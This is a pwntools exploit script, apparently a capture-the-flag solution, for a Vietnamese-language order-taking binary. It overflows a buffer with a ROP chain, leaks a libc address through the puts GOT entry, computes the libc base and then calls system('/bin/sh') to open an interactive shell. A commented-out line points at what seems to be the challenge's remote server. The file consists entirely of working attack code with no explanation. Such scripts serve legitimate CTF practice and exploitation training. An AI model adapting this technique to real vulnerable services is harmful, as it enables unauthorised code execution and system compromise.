from pwn import *

e = ELF("chall_patched")
libc = ELF("./libc.so.6")
ld = ELF("./ld-linux-x86-64.so.2")

context.binary = e

p = process('./chall_patched')
# p = remote('62.171.183.36', 30018)

pop_rbp     = 0x40115d
mov_rax_rbp = 0x401180
mov_rbp_rax = 0x401185
xor_eax     = 0x40118d
jmp_rax     = 0x4010e7
ret         = 0x40101a

place_order = 0x4011fc
order       = 0x4050a4
read        = 0x40125d

p.sendlineafter(b'> ', b'1')
p.sendlineafter(b'> ', b'A')

p.sendlineafter(b'> ', b'3')

payload = b'A' * 72
payload += p64(pop_rbp) + p64(e.got['puts'])
payload += p64(mov_rax_rbp)
payload += p64(pop_rbp) + p64(0x405010)
payload += p64(mov_rbp_rax)
payload += p64(jmp_rax)
payload += p64(xor_eax)
payload += p64(pop_rbp) + p64(order)
payload += p64(mov_rbp_rax)
payload += p64(place_order)

p.sendafter(b'Ghi chu don hang> ', payload)

p.recvuntil(b'Da dat hang. Cam on quy khach.\n')
leak_libc = u64(p.recv(6) + b'\x00\x00')
log.success(f'Leak Libc : {hex(leak_libc)}')
libc.address = leak_libc - 0x87cc0
log.success(f'Libc Base : {hex(libc.address)}')

payload = b'A' * 73
payload += p64(libc.address + 0x10f84b)
payload += p64(next(libc.search(b'/bin/sh')))
payload += p64(libc.address + 0x28a92)
payload += p64(libc.symbols['system'])

p.sendafter(b'Ghi chu don hang> ', payload)

p.interactive()